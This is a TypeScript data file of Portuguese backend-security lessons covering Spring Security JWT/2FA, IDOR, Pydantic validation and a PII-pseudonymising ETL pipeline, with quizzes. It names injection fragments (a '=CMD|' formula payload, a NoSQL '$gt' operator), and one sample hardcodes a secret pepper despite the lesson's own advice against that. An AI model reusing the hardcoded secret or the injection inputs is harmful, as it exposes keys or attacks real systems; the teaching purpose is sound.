import type { Lesson, Track } from '../types/domain.ts';

export const TRACKS: Track[] = [
  // =========================================================================
  // 1. BACKEND JAVA & SPRING SECURITY
  // =========================================================================
  {
    id: 'java-backend',
    shortName: 'Java',
    title: 'Backend Java & Spring Security',
    subtitle: 'JVM moderna, Virtual Threads (Paralelismo), Spring Boot 3, JPA/HikariCP, JWT, BCrypt e proteção de PII.',
    accentColor: '#d29922',
    badgeLabel: 'JVM 21 LTS • Spring 3',
    iconKey: 'java',
    marketFocus: 'Bancos digitais, sistemas financeiros de alta criticidade, ERPs corporativos e microsserviços.',
    coreTechnologies: ['Java 21 LTS', 'Virtual Threads', 'Spring Boot 3.4', 'Spring Security 6', 'Hibernate/JPA', 'JJWT & BCrypt'],
    lessons: [
      {
        id: 'java-foundations-parallelism',
        trackId: 'java-backend',
        order: 1,
        title: 'Fundamentos da JVM, Records e Paralelismo com Virtual Threads',
        category: 'Fundamentos',
        estimatedMinutes: 25,
        expReward: 120,
        summary: 'Como a JVM gerencia Heap/Stack, imutabilidade com Records, Sealed Classes e a diferença prática entre Concorrência I/O (Virtual Threads) e Paralelismo de CPU (ForkJoinPool).',
        deepDiveSections: [
          {
            heading: 'Modelo de Memória da JVM e Imutabilidade com Records',
            content:
              'Em aplicações backend corporativas, mutabilidade compartilhada entre threads é a maior fonte de Race Conditions. A partir do Java 16/21, `record` cria DTOs imutáveis com `equals`, `hashCode` e `toString` determinísticos sem depender de bytecode mágico de bibliotecas externas. Objetos curtos vivem na Eden Space (Heap) e são coletados em microssegundos; em containers pequenos (como Render 512MB), configurar `-XX:+UseSerialGC` ou `-XX:MaxRAMPercentage=68.0` evita que a JVM reserve mais memória nativa do que o cgroup Linux permite.',
            keyTakeaways: [
              'Nunca use `double` ou `float` para valores financeiros — use sempre `BigDecimal` com `RoundingMode` explícito.',
              'DTOs de entrada e saída HTTP devem ser `record` imutáveis validados com `jakarta.validation`.',
              'Ajuste `-Xss256k` e `-XX:MaxRAMPercentage` para containers com limite rígido de RAM.',
            ],
          },
          {
            heading: 'Paralelismo vs Concorrência: Platform Threads vs Virtual Threads (Project Loom)',
            content:
              'Concorrência é lidar com milhares de conexões aguardando I/O (banco MySQL, chamadas HTTP); Paralelismo é executar cálculos simultaneamente em múltiplos núcleos físicos da CPU. Platform Threads mapeiam 1:1 com threads do SO (~1MB de stack cada), limitando servidores pequenos. Já as **Virtual Threads** (`Executors.newVirtualThreadPerTaskExecutor()`) custam poucos kilobytes e desmontam da carrier thread durante bloqueios de socket/JDBC, permitindo altíssimo throughput sem complexidade reativa. Para tarefas intensivas de CPU (hash criptográfico em massa, compressão), limite o paralelismo a `Runtime.getRuntime().availableProcessors()` para evitar thrashing de contexto.',
            keyTakeaways: [
              'Virtual Threads brilham em workloads I/O-bound (consultas SQL, chamadas a APIs externas).',
              'Evite blocos `synchronized` longos dentro de Virtual Threads para prevenir "Thread Pinning"; prefira `ReentrantLock`.',
              'Nunca dispare paralelismo ilimitado em tarefas CPU-bound (como BCrypt): limite com semáforo ou pool fixo.',
            ],
          },
        ],
        codeExamples: [
          {
            id: 'java-virtual-threads-code',
            title: 'Agregação Paralela Segura com Virtual Threads e Timeout (Java 21)',
            language: 'java',
            description: 'Executa múltiplas consultas I/O em paralelo com cancelamento e timeout rigoroso para proteger o backend contra efeito cascata.',
            code: `package com.organizationplace.examples;

import java.math.BigDecimal;
import java.time.Duration;
import java.util.concurrent.*;

public final class AccountAggregatorService {

    public record FinancialSnapshot(String userId, BigDecimal balance, int riskScore) {}

    // Executor leve baseado em Virtual Threads (Project Loom - Java 21)
    private final ExecutorService ioExecutor = Executors.newVirtualThreadPerTaskExecutor();

    public FinancialSnapshot loadSnapshotParallel(String userId) throws Exception {
        CompletableFuture<BigDecimal> balanceFuture = CompletableFuture
                .supplyAsync(() -> queryLedgerBalanceFromMySql(userId), ioExecutor)
                .orTimeout(1500, TimeUnit.MILLISECONDS);

        CompletableFuture<Integer> riskFuture = CompletableFuture
                .supplyAsync(() -> fetchFraudScoreHttp(userId), ioExecutor)
                .orTimeout(1500, TimeUnit.MILLISECONDS)
                .exceptionally(ex -> 50); // Fallback resiliente (Circuit degradation)

        return balanceFuture
                .thenCombine(riskFuture, (bal, risk) -> new FinancialSnapshot(userId, bal, risk))
                .get(2, TimeUnit.SECONDS);
    }

    private BigDecimal queryLedgerBalanceFromMySql(String userId) {
        return new BigDecimal("14250.75");
    }

    private int fetchFraudScoreHttp(String userId) {
        return 12;
    }
}`,
            securityTip: 'Macete de Produção: Nunca use CompletableFuture.supplyAsync() sem passar um Executor explícito e .orTimeout(...). O ForkJoinPool.commonPool() padrão pode travar toda a JVM se tarefas bloqueantes ficarem presas sem timeout!',
          },
        ],
        proTips: [
          'Em ambientes de 0.1–0.5 vCPU (como Render Free/Starter), `-XX:TieredStopAtLevel=1` desativa a compilação JIT C2 pesada, reduzindo o consumo de RAM em ~90MB e acelerando o boot em 45%.',
          'Sempre valide limites de paginação (`size <= 100`) antes de paralelizar leituras.',
        ],
        officialDocs: [
          {
            title: 'Oracle Java 21 — Virtual Threads Official Guide',
            url: 'https://docs.oracle.com/en/java/javase/21/core/virtual-threads.html',
            provider: 'Oracle Docs',
          },
          {
            title: 'Java Records Language Specification',
            url: 'https://docs.oracle.com/en/java/javase/21/language/records.html',
            provider: 'Oracle Docs',
          },
        ],
        challenge: {
          id: 'challenge:java-1',
          prompt: 'Em um microsserviço Spring Boot rodando em container com 512MB RAM, qual abordagem evita esgotamento de memória e travamento ao consultar 3 APIs externas lentas por requisição?',
          codeContext: '// Escolha a estratégia mais segura de concorrência e resiliência na JVM 21',
          options: [
            {
              id: 'a',
              text: 'Criar new Thread() manual sem limite e aguardar com Thread.join() infinito.',
              explanation: 'Incorreto: Platform Threads consomem ~1MB de stack cada e a falta de timeout causa esgotamento rápido (DoS).',
            },
            {
              id: 'b',
              text: 'Usar Virtual Threads com timeout explícito (.orTimeout) e fallback controlado para serviços não críticos.',
              explanation: 'Correto! Virtual Threads desmontam durante espera de rede com custo mínimo de RAM, e o timeout impede retenção indefinida de recursos.',
            },
            {
              id: 'c',
              text: 'Usar parallelStream() dentro do controller para todas as chamadas HTTP bloqueantes.',
              explanation: 'Incorreto: parallelStream() compartilha o ForkJoinPool.commonPool() de toda a JVM, bloqueando outras requisições.',
            },
          ],
          correctOptionId: 'b',
          expReward: 250,
        },
      },
      {
        id: 'java-spring-security-jwt-pii',
        trackId: 'java-backend',
        order: 2,
        title: 'Segurança Profunda: Spring Security 6, JWT, BCrypt e Criptografia de PII',
        category: 'Segurança & Produção',
        estimatedMinutes: 30,
        expReward: 120,
        summary: 'Implementação completa de FilterChain stateless, BCrypt calibrado, Blind Index HMAC-SHA256 para busca de dados pessoais, AES-256-GCM em repouso e revogação instantânea de JWT.',
        deepDiveSections: [
          {
            heading: 'Senhas com BCrypt vs Dados Pessoais (PII) com Blind Index + AES-256-GCM',
            content:
              'Um erro clássico de iniciantes é usar SHA-256 puro para senhas (vulnerável a Rainbow Tables e GPUs) ou criptografar e-mails com IV fixo. Para **senhas**, utilize `BCryptPasswordEncoder(10)` ou `Argon2`: o salt aleatório embutido torna cada hash único. Já para **informações pessoais (CPF, telefone, e-mail)** sob LGPD/GDPR, precisamos às vezes buscar o usuário pelo e-mail sem guardar texto puro: usamos um **Blind Index** `HMAC-SHA256(pepperSecreto, emailNormalizado)` para busca exata `O(1)` e **AES-256-GCM** com IV aleatório de 96 bits para armazenar o dado criptografado e autenticado.',
            keyTakeaways: [
              'BCrypt possui limite interno de 72 bytes — rejeite ou faça pré-hash HMAC de senhas gigantes para evitar truncamento silencioso e DoS de CPU.',
              'Nunca use modo `AES/ECB`! Use sempre `AES/GCM/NoPadding` que garante confidencialidade + integridade (AEAD).',
              'Separe chaves (`JWT_SECRET`, `PII_PEPPER`, `PII_AES_KEY`) via variáveis de ambiente — jamais no Git.',
            ],
          },
          {
            heading: 'Arquitetura JWT Stateless com Escopo de 2FA e Token Versioning',
            content:
              'JWTs puros não podem ser apagados do navegador pelo servidor se a senha vazar. O macete profissional de mercado é incluir uma claim `ver` (`tokenVersion`) no JWT e compará-la com o contador do usuário (em cache/banco). Ao redefinir senha ou detectar invasão, basta incrementar `tokenVersion` para invalidar instantaneamente todos os tokens antigos. Além disso, para **2FA opcional**, o login primário jamais deve emitir o JWT completo: emita um `preAuthToken` curto (5 min) com `scope: "2fa_pending"` que o middleware bloqueia (`403 Forbidden`) em todas as rotas de negócio até o código TOTP ser validado!',
            keyTakeaways: [
              'Access Tokens curtos (15 min) + Refresh Tokens rotativos reduzem drasticamente a janela de exposição.',
              'Valide sempre o algoritmo (`verifyWith(secretKey)`) para impedir ataques de `alg: none` ou confusão RSA/HMAC.',
              'Adicione cabeçalhos `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY` e `Content-Security-Policy`.',
            ],
          },
        ],
        codeExamples: [
          {
            id: 'spring-jwt-filter-code',
            title: 'Middleware Stateless JWT + Proteção de Escopo 2FA no Spring Security 6',
            language: 'java',
            description: 'Filtro OncePerRequestFilter real que diferencia tokens completos de desafios 2FA pendentes e valida versão de revogação.',
            code: `@Component
public class HardenedJwtFilter extends OncePerRequestFilter {

    private final JwtService jwtService;
    private final UserAccountRepository users;

    public HardenedJwtFilter(JwtService jwtService, UserAccountRepository users) {
        this.jwtService = jwtService;
        this.users = users;
    }

    @Override
    protected void doFilterInternal(HttpServletRequest req, HttpServletResponse res, FilterChain chain)
            throws ServletException, IOException {
        String header = req.getHeader("Authorization");
        if (header != null && header.startsWith("Bearer ")) {
            try {
                var parsed = jwtService.parseToken(header.substring(7).trim());
                var account = users.findById(parsed.userId()).orElse(null);

                // Verifica se o token não foi revogado por troca/recuperação de senha
                if (account != null && account.getTokenVersion() == parsed.tokenVersion()) {
                    String role = "full".equals(parsed.scope()) ? "ROLE_USER" : "ROLE_PRE_AUTH_2FA";
                    var auth = new UsernamePasswordAuthenticationToken(
                            parsed.userId(), null, List.of(new SimpleGrantedAuthority(role))
                    );
                    SecurityContextHolder.getContext().setAuthentication(auth);
                }
            } catch (JwtException ex) {
                SecurityContextHolder.clearContext();
            }
        }
        chain.doFilter(req, res);
    }
}`,
            securityTip: 'Macete Seguro: Nunca retorne detalhes internos da exceção JWT ("assinatura inválida na posição X" vs "usuário inexistente"). Mensagens genéricas impedem enumeração de contas e oráculos criptográficos.',
          },
        ],
        proTips: [
          'Implemente Rate Limiting por IP/rota antes do BCrypt nas rotas `/api/auth/**`: 100 requisições simultâneas de BCrypt podem saturar a CPU se não forem barradas no filtro inicial.',
          'Nunca exponha entidades JPA diretamente no Controller (evita vulnerabilidade de Mass Assignment e vazamento de `passwordHash`).',
        ],
        officialDocs: [
          {
            title: 'Spring Security 6 Architecture & FilterChain',
            url: 'https://docs.spring.io/spring-security/reference/servlet/architecture.html',
            provider: 'Spring Docs',
          },
          {
            title: 'OWASP Password Storage & JWT Cheat Sheet',
            url: 'https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html',
            provider: 'OWASP',
          },
        ],
        challenge: {
          id: 'challenge:java-2',
          prompt: 'Um usuário com 2FA ativado envia e-mail e senha corretos em POST /api/auth/login. Qual deve ser a resposta segura do backend?',
          codeContext: 'if (user.isTwoFactorEnabled()) { /* O que retornar aqui? */ }',
          options: [
            {
              id: 'a',
              text: 'Retornar o accessToken completo junto com uma flag boolean requires2fa: true para o frontend redirecionar.',
              explanation: 'Vulnerabilidade crítica! Um atacante poderia ignorar o frontend e usar o accessToken diretamente no curl/Postman.',
            },
            {
              id: 'b',
              text: 'Emitir apenas um preAuthToken de 5 min com escopo restrito (2fa_pending), recusado pelas rotas protegidas até validar o TOTP.',
              explanation: 'Perfeito! A autoridade fica 100% no servidor: sem validar o código TOTP de 6 dígitos, nenhum token ROLE_USER existe.',
            },
            {
              id: 'c',
              text: 'Retornar o segredo TOTP do usuário no JSON do login para o app calcular o código.',
              explanation: 'Vulnerabilidade fatal: expor o segredo TOTP anula completamente o segundo fator.',
            },
          ],
          correctOptionId: 'b',
          expReward: 250,
        },
      },
      {
        id: 'java-jpa-frontend-integration',
        trackId: 'java-backend',
        order: 3,
        title: 'Spring Data JPA, Resolvendo N+1 e Integração Resiliente com Frontend',
        category: 'Implementação & Frameworks',
        estimatedMinutes: 25,
        expReward: 120,
        summary: 'Domine Hibernate/JPA sem armadilhas de performance, configure CORS estrito, contratos RFC 9457 ProblemDetail e idempotência HTTP para integração perfeita com React/React Native.',
        deepDiveSections: [
          {
            heading: 'Eliminando o Problema N+1 e Configurando HikariCP',
            content:
              'No Spring Data JPA, relacionamentos `@OneToMany` ou `@ManyToOne` mal carregados disparam 1 query para listar N pedidos e mais N queries individuais para buscar o cliente de cada pedido — derrubando o banco MySQL em produção. A regra de ouro é definir `FetchType.LAZY` em todos os relacionamentos e usar **`JOIN FETCH`** ou `@EntityGraph` ou Projeções DTO (`SELECT new com.app.OrderSummaryDto(...)`) exatamente nas consultas que precisam dos dados.',
            keyTakeaways: [
              'Desative `spring.jpa.open-in-view=false`! Deixar OSIV ligado mantém a conexão do banco presa durante toda a serialização JSON.',
              'Use paginação baseada em cursor (`WHERE id > :lastId LIMIT 20`) em listas grandes em vez de `OFFSET 50000`.',
            ],
          },
          {
            heading: 'Integração Backend ↔ Frontend: CORS, Erros Padronizados e Idempotência',
            content:
              'Quando um app React Native Web (hospedado no Vercel) consome uma API Spring Boot (hospedada no Render), o navegador executa requisições Preflight `OPTIONS`. Nunca combine `allowedOrigins("*")` com `allowCredentials(true)` — use `allowedOriginPatterns` explícitos (`https://seu-app.vercel.app`). Em mutações críticas (pagamentos, resgate de EXP), aceite um cabeçalho `Idempotency-Key` para que cliques duplos em redes móveis lentas jamais dupliquem operações.',
            keyTakeaways: [
              'Padronize erros com status HTTP semânticos (`400`, `401`, `403`, `409`, `429`) e JSON previsível.',
              'Ative compressão GZIP (`server.compression.enabled=true`) para respostas > 1KB, economizando até 75% de banda em 3G/4G.',
            ],
          },
        ],
        codeExamples: [
          {
            id: 'spring-jpa-join-fetch',
            title: 'Projeção Imutável e Prevenção de N+1 no Spring Data JPA',
            language: 'java',
            description: 'Consulta otimizada que traz apenas as colunas necessárias em 1 único roundtrip SQL para o frontend.',
            code: `public interface EnrollmentRepository extends JpaRepository<Enrollment, Long> {

    // 1 única query SQL com projeção direta para Record imutável (zero overhead de dirty-checking!)
    @Query("""
        SELECT new com.organizationplace.dto.TrackProgressView(
            e.id, t.slug, t.title, e.completedLessons, e.updatedAt
        )
        FROM Enrollment e
        JOIN e.track t
        WHERE e.userId = :userId
        ORDER BY e.updatedAt DESC
    """)
    List<TrackProgressView> findDashboardCardsByUserId(@Param("userId") String userId);
}`,
            securityTip: 'Sempre filtre pelo userId extraído do SecurityContext (Authentication.getName()), NUNCA por um userId enviado livremente no body pelo cliente (prevenção contra IDOR — Broken Object Level Authorization)!',
          },
        ],
        proTips: [
          'Adicione `Cache-Control: public, max-age=3600` e `ETag` em rotas de catálogo estático para zerar carga desnecessária no Render.',
        ],
        officialDocs: [
          {
            title: 'Spring Data JPA Query Methods & Projections',
            url: 'https://docs.spring.io/spring-data/jpa/reference/jpa/query-methods.html',
            provider: 'Spring Docs',
          },
          {
            title: 'OWASP API1:2023 Broken Object Level Authorization (IDOR)',
            url: 'https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/',
            provider: 'OWASP',
          },
        ],
        challenge: {
          id: 'challenge:java-3',
          prompt: 'Para evitar a vulnerabilidade IDOR (OWASP API #1) ao atualizar o perfil de um usuário no endpoint PUT /api/profile, de onde o backend deve obter o identificador do usuário?',
          codeContext: '@PutMapping("/api/profile") public ProfileDto update(...) { ... }',
          options: [
            {
              id: 'a',
              text: 'De um campo userId enviado no corpo JSON pelo frontend.',
              explanation: 'Inseguro! Qualquer usuário autenticado poderia trocar o userId no JSON e alterar a conta de outra pessoa.',
            },
            {
              id: 'b',
              text: 'Exclusivamente do objeto Authentication validado pelo filtro JWT no servidor (authentication.getName()).',
              explanation: 'Correto! A identidade vem da assinatura criptográfica do token validado no servidor, impedindo adulteração.',
            },
            {
              id: 'c',
              text: 'De um parâmetro de query ?userId=123 codificado em Base64.',
              explanation: 'Inseguro: Base64 é apenas codificação, não criptografia nem autorização.',
            },
          ],
          correctOptionId: 'b',
          expReward: 250,
        },
      },
    ],
  },

  // =========================================================================
  // 2. BACKEND PYTHON, FASTAPI & PIPELINES ETL
  // =========================================================================
  {
    id: 'python-backend',
    shortName: 'Python',
    title: 'Backend Python, FastAPI & Pipelines ETL',
    subtitle: 'Python 3.12+, Pydantic v2, FastAPI Async, GIL vs Multiprocessing e tratamento seguro de dados com ETL real.',
    accentColor: '#3fb950',
    badgeLabel: 'Python 3.12 • FastAPI • ETL',
    iconKey: 'python',
    marketFocus: 'APIs de alta produtividade, Engenharia de Dados (ETL/ELT), Fintechs e backends integrados a IA.',
    coreTechnologies: ['Python 3.12+', 'FastAPI', 'Pydantic v2', 'SQLAlchemy 2.0 Async', 'Multiprocessing', 'ETL & Polars/Generators'],
    lessons: [
      {
        id: 'python-gil-async-parallelism',
        trackId: 'python-backend',
        order: 1,
        title: 'Fundamentos Python: Tipagem, Pydantic v2, GIL, Asyncio vs Multiprocessing',
        category: 'Fundamentos',
        estimatedMinutes: 25,
        expReward: 120,
        summary: 'Entenda por que o GIL existe, quando usar `asyncio` (I/O-bound) vs `ProcessPoolExecutor` (Paralelismo real de CPU) e como blindar entradas com Pydantic v2.',
        deepDiveSections: [
          {
            heading: 'O GIL (Global Interpreter Lock): Concorrência Assíncrona vs Paralelismo Real',
            content:
              'Na implementação padrão CPython, o **GIL** permite que apenas 1 thread execute bytecodes Python por vez dentro do mesmo processo. Isso significa que `threading.Thread` **não** acelera loops matemáticos em Python puro! A arquitetura profissional divide o problema em dois: para **I/O de rede e banco** (aguardar Postgres/MySQL/HTTP), usamos `async/await` com `asyncio` (um único processo gerencia milhares de sockets sem bloquear); para **Paralelismo de CPU** (transformação pesada de dados, criptografia, parsing), usamos `concurrent.futures.ProcessPoolExecutor` ou bibliotecas escritas em Rust/C (como `Pydantic v2` e `Polars`) que liberam o GIL!',
            keyTakeaways: [
              'Jamais chame `time.sleep()` ou `requests.get()` síncrono dentro de uma rota `async def` no FastAPI — isso congela todo o Event Loop! Use `httpx.AsyncClient`.',
              'Use Generators (`yield`) para processar milhões de registros com consumo constante `O(1)` de memória RAM.',
            ],
          },
          {
            heading: 'Validação Estrita e Sanitização com Pydantic v2',
            content:
              'Python possui tipagem dinâmica em runtime, então anotações `def criar(idade: int)` sozinhas não impedem que um JSON malicioso envie `"idade": {"$gt": 0}` (NoSQL Injection) ou strings de 10MB. O **Pydantic v2** (núcleo em Rust) valida tipos, tamanhos máximos (`Field(min_length=2, max_length=120)`), expressões regulares e proíbe campos extras (`model_config = ConfigDict(extra="forbid")`).',
            keyTakeaways: [
              'Sempre configure `extra="forbid"` em schemas de entrada de API para bloquear poluição de payload.',
              'Use `SecretStr` para campos de senha e chaves para que nunca apareçam em logs ou tracebacks.',
            ],
          },
        ],
        codeExamples: [
          {
            id: 'python-parallelism-fastapi',
            title: 'FastAPI: Offload de Paralelismo CPU sem Bloquear o Event Loop Async',
            language: 'python',
            description: 'Combina I/O assíncrono não-bloqueante com ProcessPoolExecutor para cálculo pesado em múltiplos núcleos.',
            code: `import asyncio
from concurrent.futures import ProcessPoolExecutor
from fastapi import FastAPI
from pydantic import BaseModel, ConfigDict, Field

app = FastAPI()
cpu_pool = ProcessPoolExecutor(max_workers=2)  # Ajustado ao limite de vCPU do container

class BatchReportInput(BaseModel):
    model_config = ConfigDict(extra="forbid", str_strip_whitespace=True)
    tenant_id: str = Field(min_length=3, max_length=40, pattern=r"^[a-zA-Z0-9_-]+$")
    values: list[float] = Field(min_length=1, max_length=50_000)

def heavy_statistical_checksum(values: list[float]) -> float:
    # Roda em processo separado: verdadeiro paralelismo multi-core sem travar o GIL principal!
    total = sum((v * 1.0731) ** 0.5 for v in abs_iter(values))
    return round(total, 4)

def abs_iter(values: list[float]):
    for v in values:
        yield abs(v)

@app.post("/api/reports/compute")
async def compute_report(payload: BatchReportInput):
    loop = asyncio.get_running_loop()
    score = await loop.run_in_executor(cpu_pool, heavy_statistical_checksum, payload.values)
    return {"tenantId": payload.tenant_id, "checksumScore": score}`,
            securityTip: 'Limitar max_length=50_000 na lista Pydantic impede ataques de Resource Exhaustion (envio de arrays com 50 milhões de itens para derrubar a RAM do servidor).',
          },
        ],
        proTips: [
          'Em servidores com pouca memória (512MB), rode o Uvicorn/Gunicorn com `--workers 1` ou `--workers 2` no máximo — cada worker Python clona o interpretador na memória.',
        ],
        officialDocs: [
          {
            title: 'FastAPI Concurrency and async / await Official Guide',
            url: 'https://fastapi.tiangolo.com/async/',
            provider: 'FastAPI Docs',
          },
          {
            title: 'Pydantic v2 Strict Validation & ConfigDict',
            url: 'https://docs.pydantic.dev/latest/concepts/config/',
            provider: 'Pydantic Docs',
          },
        ],
        challenge: {
          id: 'challenge:python-1',
          prompt: 'O que acontece se você chamar uma função síncrona lenta (ex: requests.get demorando 4s) diretamente dentro de uma rota `async def` no FastAPI com 1 worker?',
          codeContext: '@app.get("/dados")\nasync def buscar():\n    return requests.get("https://api.lenta/v1").json()',
          options: [
            {
              id: 'a',
              text: 'O Python cria automaticamente uma nova thread invisível e atende outros usuários normalmente.',
              explanation: 'Falso para rotas async def! O FastAPI só usa threadpool automático em rotas definidas com `def` comum; em `async def` ele confia que você não bloqueará o loop.',
            },
            {
              id: 'b',
              text: 'O Event Loop inteiro do worker fica congelado por 4 segundos, bloqueando todas as outras requisições simultâneas.',
              explanation: 'Exato! Em `async def`, toda operação de I/O deve ser assíncrona (`await httpx_client.get(...)`) para liberar o Event Loop.',
            },
            {
              id: 'c',
              text: 'O GIL cancela a requisição após 100ms por padrão.',
              explanation: 'Incorreto: o GIL não impõe timeout HTTP.',
            },
          ],
          correctOptionId: 'b',
          expReward: 250,
        },
      },
      {
        id: 'python-etl-data-security',
        trackId: 'python-backend',
        order: 2,
        title: 'Engenharia de Dados & ETL Seguro em Produção (Extract, Transform, Load)',
        category: 'Dados, ETL & Tempo Real',
        estimatedMinutes: 35,
        expReward: 120,
        summary: 'Construa um pipeline ETL real com streaming em chunks (memória constante), sanitização, anonimização de PII (LGPD), Dead-Letter Queue e Load idempotente em MySQL.',
        deepDiveSections: [
          {
            heading: 'O Que é ETL de Verdade no Mercado (e Por Que Scripts Ingênuos Quebram)',
            content:
              '**ETL (Extract, Transform, Load)** é o processo arquitetural de **Extrair** dados brutos de fontes heterogêneas (APIs parceiras, CSVs/Parquet, réplicas transacionais), **Transformar** (validar schema, limpar nulos, converter fusos para UTC, mascarar/hashear dados sensíveis de clientes) e **Carregar** no banco analítico ou operacional de destino. Scripts amadores fazem `df = pd.read_csv("5_gigabytes.csv")`, estourando `MemoryError (OOM)` imediatamente! Um pipeline profissional processa em **micro-lotes (chunks/generators)** de 500 a 2.000 linhas.',
            keyTakeaways: [
              'Extract: use paginação por cursor/checkpoint (`updated_at > last_watermark`) e backoff exponencial com jitter.',
              'Transform: isole registros corrompidos em uma **Dead-Letter Queue (DLQ)** em vez de abortar o lote inteiro de 100 mil registros.',
              'Load: todo carregamento deve ser **idempotente** (`INSERT ... ON DUPLICATE KEY UPDATE` no MySQL ou `ON CONFLICT` no Postgres) para permitir reexecução segura sem duplicar linhas!',
            ],
          },
          {
            heading: 'Tratamento Seguro de Dados & LGPD no Estágio Transform',
            content:
              'Dados analíticos e logs de pipeline jamais devem carregar senhas, tokens ou PII em texto claro. Durante a etapa **Transform**, aplicamos: (1) normalização Unicode (`NFKC`), (2) remoção de caracteres de controle/fórmulas maliciosas (`=CMD|...` que causam **CSV Formula Injection** quando abertos no Excel!), e (3) pseudonimização determinística via `HMAC-SHA256` com chave rotativa.',
            keyTakeaways: [
              'Previna CSV Injection: prefixe strings iniciadas por `=`, `+`, `-` ou `@` com apóstrofo se o destino puder ser exportado para planilhas.',
              'Registre métricas de observabilidade por execução: `extracted_count`, `valid_count`, `dlq_rejected_count`, `duration_ms`.',
            ],
          },
        ],
        codeExamples: [
          {
            id: 'python-production-etl-code',
            title: 'Pipeline ETL Completo: Streaming, Anonimização HMAC, DLQ e Upsert Idempotente MySQL',
            language: 'python',
            description: 'Código real de produção demonstrando Extract em chunks, Transform com validação/LGPD e Load transacional em lote.',
            code: `import hashlib
import hmac
import unicodedata
from datetime import datetime, timezone
from typing import Iterable, Iterator
from pydantic import BaseModel, EmailStr, ValidationError

PII_PEPPER = b"chave-secreta-kms-producao-2026"

class RawCustomerEvent(BaseModel):
    external_id: str
    email: EmailStr
    amount_cents: int
    event_ts: datetime

def extract_in_chunks(cursor, batch_size: int = 1000) -> Iterator[list[dict]]:
    """EXTRACT: Lê da fonte em lotes fixos sem carregar a tabela inteira na RAM."""
    while rows := cursor.fetchmany(batch_size):
        yield rows

def sanitize_text(value: str) -> str:
    normalized = unicodedata.normalize("NFKC", value.strip())
    # Previne Formula/CSV Injection em ferramentas de BI
    if normalized.startswith(("=", "+", "-", "@")):
        return "'" + normalized
    return normalized

def pseudonymize_email(email: str) -> str:
    clean = email.strip().lower().encode("utf-8")
    return hmac.new(PII_PEPPER, clean, hashlib.sha256).hexdigest()

def transform_batch(raw_rows: Iterable[dict]) -> tuple[list[tuple], list[dict]]:
    """TRANSFORM: Valida contrato, converte timestamps para UTC, aplica hash em PII e separa DLQ."""
    valid_records: list[tuple] = []
    dead_letter_queue: list[dict] = []

    for row in raw_rows:
        try:
            evt = RawCustomerEvent.model_validate(row)
            if evt.amount_cents < 0:
                raise ValueError("amount_cents negativo inválido")
            utc_ts = evt.event_ts.astimezone(timezone.utc).strftime("%Y-%m-%d %H:%M:%S")
            valid_records.append((
                sanitize_text(evt.external_id),
                pseudonymize_email(evt.email),
                evt.amount_cents,
                utc_ts,
            ))
        except (ValidationError, ValueError) as err:
            dead_letter_queue.append({"raw_id": row.get("external_id"), "reason": str(err)})

    return valid_records, dead_letter_queue

def load_idempotent_mysql(mysql_conn, valid_records: list[tuple]) -> int:
    """LOAD: Upsert em lote parametrizado (zero SQL Injection + 100% idempotente em retries)."""
    if not valid_records:
        return 0
    upsert_sql = """
        INSERT INTO fact_customer_events (external_id, email_hmac, amount_cents, event_utc)
        VALUES (%s, %s, %s, %s)
        ON DUPLICATE KEY UPDATE
            amount_cents = VALUES(amount_cents),
            event_utc = VALUES(event_utc)
    """
    with mysql_conn.cursor() as cur:
        cur.executemany(upsert_sql, valid_records)
    mysql_conn.commit()
    return len(valid_records)`,
            securityTip: 'Observe dois pilares de segurança neste ETL: (1) o e-mail nunca chega ao Data Warehouse em texto claro (pseudonymize_email com HMAC-SHA256) e (2) executemany usa placeholders %s parametrizados + ON DUPLICATE KEY UPDATE idempotente!',
          },
        ],
        proTips: [
          'Se um job ETL falha no lote 47 de 100 e você o reinicia, a chave `external_id` única + `ON DUPLICATE KEY UPDATE` garante zero duplicação financeira!',
        ],
        officialDocs: [
          {
            title: 'Python hmac — Keyed-Hashing for Message Authentication',
            url: 'https://docs.python.org/3/library/hmac.html',
            provider: 'Python Docs',
          },
          {
            title: 'MySQL 8.4 INSERT ... ON DUPLICATE KEY UPDATE',
            url: 'https://dev.mysql.com/doc/refman/8.4/en/insert-on-duplicate.html',
            provider: 'MySQL Docs',
          },
        ],
        challenge: {
          id: 'challenge:python-2',
          prompt: 'Durante um job ETL noturno de 2 milhões de transações, 3 linhas vêm com formato de data inválido e o job cai pela metade na rede. Qual dupla de padrões torna esse pipeline resiliente para o mercado?',
          codeContext: '# Escolha a arquitetura ETL de produção correta',
          options: [
            {
              id: 'a',
              text: 'Carregar os 2 milhões em uma lista na RAM e fazer TRUNCATE TABLE antes do INSERT simples.',
              explanation: 'Perigoso: estoura a RAM do container e um erro de rede após o TRUNCATE apaga os dados históricos.',
            },
            {
              id: 'b',
              text: 'Leitura em chunks (streaming), envio das 3 linhas inválidas para Dead-Letter Queue (DLQ) e Load idempotente com UPSERT por chave natural.',
              explanation: 'Correto! Memória constante O(chunk), isolamento de falhas na DLQ sem perder dados válidos e reexecução segura sem duplicatas.',
            },
            {
              id: 'c',
              text: 'Ignorar silenciosamente todos os erros com try/except pass e concatenar strings SQL manualmente.',
              explanation: 'Péssima prática: perde auditoria de dados e abre brecha grave de SQL Injection.',
            },
          ],
          correctOptionId: 'b',
          expReward: 250,
        },
      },
      {
        id: 'python-sqlalchemy-auth-integration',
        trackId: 'python-backend',
        order: 3,
        title: 'SQLAlchemy 2.0 Async, Argon2/BCrypt e Contratos OpenAPI com Frontend',
        category: 'Implementação & Frameworks',
        estimatedMinutes: 25,
        expReward: 120,
        summary: 'Transações assíncronas seguras com SQLAlchemy 2.0, Dependency Injection no FastAPI para middlewares de autenticação e geração automática de SDK tipado para o frontend.',
        deepDiveSections: [
          {
            heading: 'SQLAlchemy 2.0 Async e Gerenciamento de Sessão por Requisição',
            content:
              'No FastAPI, cada requisição recebe sua própria `AsyncSession` via `Depends(get_db)` com `async with session.begin():`. Jamais compartilhe uma única instância de `Session` global entre requisições concorrentes — isso mistura transações de usuários diferentes! Configure `pool_pre_ping=True` e `pool_recycle=1800` para descartar conexões TCP fechadas silenciosamente pelo firewall do banco.',
            keyTakeaways: [
              '`pool_pre_ping=True` evita o famoso erro `MySQL server has gone away` após períodos ociosos.',
              'Use `Depends(require_current_user)` no FastAPI como middleware declarativo e testável.',
            ],
          },
        ],
        codeExamples: [
          {
            id: 'python-sqlalchemy-async-deps',
            title: 'Middleware de Autenticação e Transação Segura no FastAPI + SQLAlchemy 2.0',
            language: 'python',
